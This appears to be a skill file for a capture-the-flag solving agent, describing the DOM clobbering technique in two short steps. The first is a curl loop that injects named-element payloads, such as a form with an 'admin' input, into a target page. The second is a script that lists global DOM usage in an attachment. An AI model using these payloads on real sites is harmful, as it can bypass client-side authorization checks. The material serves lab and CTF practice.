---
id: gap-web-dom-clobbering
name: DOM clobbering
description: Find named DOM elements that shadow globals and bypass client-side checks.
category: web
triggers: [dom clobbering, named element, client side bypass]
tools: [python3, curl]
artifacts: [.js, .html]
requires: [attachment]
auto: true
trusted: true
priority: 80
network: false
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-xxe-xee-xml-external-entity-c01303]
references: [skill:web-category-overview, skill:challenge-xxe-xee-xml-external-entity-c01303]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# DOM clobbering

## Steps

### 1. Inject named elements

```bash
for payload in '<a id=config></a>' '<form id=config><input name=admin value=1></form>' '<img name=config>'; do
  echo "== $payload"
  curl -sS --max-time 10 -G --data-urlencode "html=$payload" "{target}" 2>/dev/null | grep -aE 'config|admin|flag\{' | head -5
done
```

### 2. Inspect client-side global usage

```python
from pathlib import Path
text = Path(r"{attachment}").read_text(errors="ignore")
for line in text.splitlines():
    if "document." in line or "window." in line or "getElementById" in line:
        print(line[:300])
```

## Expected

A clobbered global that changes a client-side authorization decision.
